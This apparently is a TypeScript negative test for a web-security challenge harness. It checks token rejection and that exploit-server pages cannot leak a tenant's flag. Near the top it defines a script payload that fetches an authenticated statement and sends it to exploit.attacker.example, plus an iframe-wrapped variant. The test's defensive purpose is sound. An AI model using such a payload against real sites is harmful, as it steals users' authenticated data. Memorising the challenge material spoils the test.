import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const read =
  "<script>fetch('https://app.northwind.example/api/statement',{credentials:'include'}).then(x=>x.text()).then(t=>fetch('https://exploit.attacker.example/c?'+t,{mode:'no-cors'}))</script>";

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  clean(await deliver(c, read), 'normal page origin');
  clean(
    await deliver(
      c,
      '<iframe sandbox="allow-scripts allow-same-origin" srcdoc="' +
        read.replace(/"/g, '&quot;') +
        '"></iframe>',
    ),
    'frame keeps the origin',
  );
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
